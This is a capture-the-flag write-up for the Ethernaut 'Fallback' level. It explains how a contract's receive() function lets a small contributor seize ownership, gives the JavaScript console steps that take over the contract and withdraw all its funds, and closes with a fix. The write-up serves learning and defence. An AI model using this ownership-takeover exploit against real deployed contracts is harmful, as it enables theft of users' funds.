# [Challenge 1: Fallback](https://ethernaut.openzeppelin.com/level/0x3c34A342b2aF5e885FcaA3800dB5B205fEfa3ffB)

The goal of the challenge is to withdraw all funds from the contract.

## 1. Understanding.
This contract assumes that everyone can `contribute`, but only owner can `withdraw`. There are two ways to become the owner:
1. One should send at least 1,000 ETH via `contribute`, which restricts the max amount of ETH to `0.001`. That makes it very expensive and long.
2. One can send ETH directly to the contract (since `receive()` is present), but should already have contributed something and send more than 0 ETH.

## 2. Hypothesize.
Looking at the two ways of becoming the owner, I came to the conclusion that the second way seems as a real vulnerability to the `onlyOwner` assumption. Indeed, the logic inside `receive()` undermines all previously stated security measures, allowing basically anyone who payed up to `0.001` ETH to become the owner.

**So, I pre-identified the necessary steps:**
1. Send something like `0.0001` ETH via `contribute()`;
2. Send any amount of ETH (let's also say `0.0001`), but this time directly to the contract, exploiting `receive()`;
3. After becoming the owner, `withdraw()` all funds.

## 3. Attack.
Here I used developer console, since all the actions above could be performed without the need to write a contract. The attack went like this:

**Step 1: send ETH via `contribute()`**
```javascript
await contract.contribute({
    value: toWei("0.0001", "ether")
});
```

Additionally, I checked the recorded `contributions` amount:
```javascript
await contract.getContribution();
```
It gave me `100000000000000` which is `0.0001` ETH - the transaction passed.

**Step 2: send ETH directly to the contract**
```javascript
await sendTransaction({
    from: player,
    to: instance,
    value: toWei("0.0001", "ether")
});
```

Check if I became the owner:
```javascript
await contract.owner();
```

The output was my address - now I have control over the contract.

**Step 3: withdraw all funds**
```javascript
await contract.withdraw();
```

Let's check the contract's balance:
```javascript
await getBalance(instance);
```

**Return: `"0"` - all funds are gone. Challenge passed.**

## 4. Prevent.
This contract was deliberaltely rigged to be exploited in an obvious way, but still the best security measure here would be to get rid of the logic inside `receive()` or, even better, replace it with calling `contribute()`, preventing from both intentional and unintentional direct sending of ETH and keep the accounting consistent no matter which way funds were received.
And it's also better to entirely replace the ownership changing behaviour (if it's not intentional) and keep it separate from contribution accounting at all.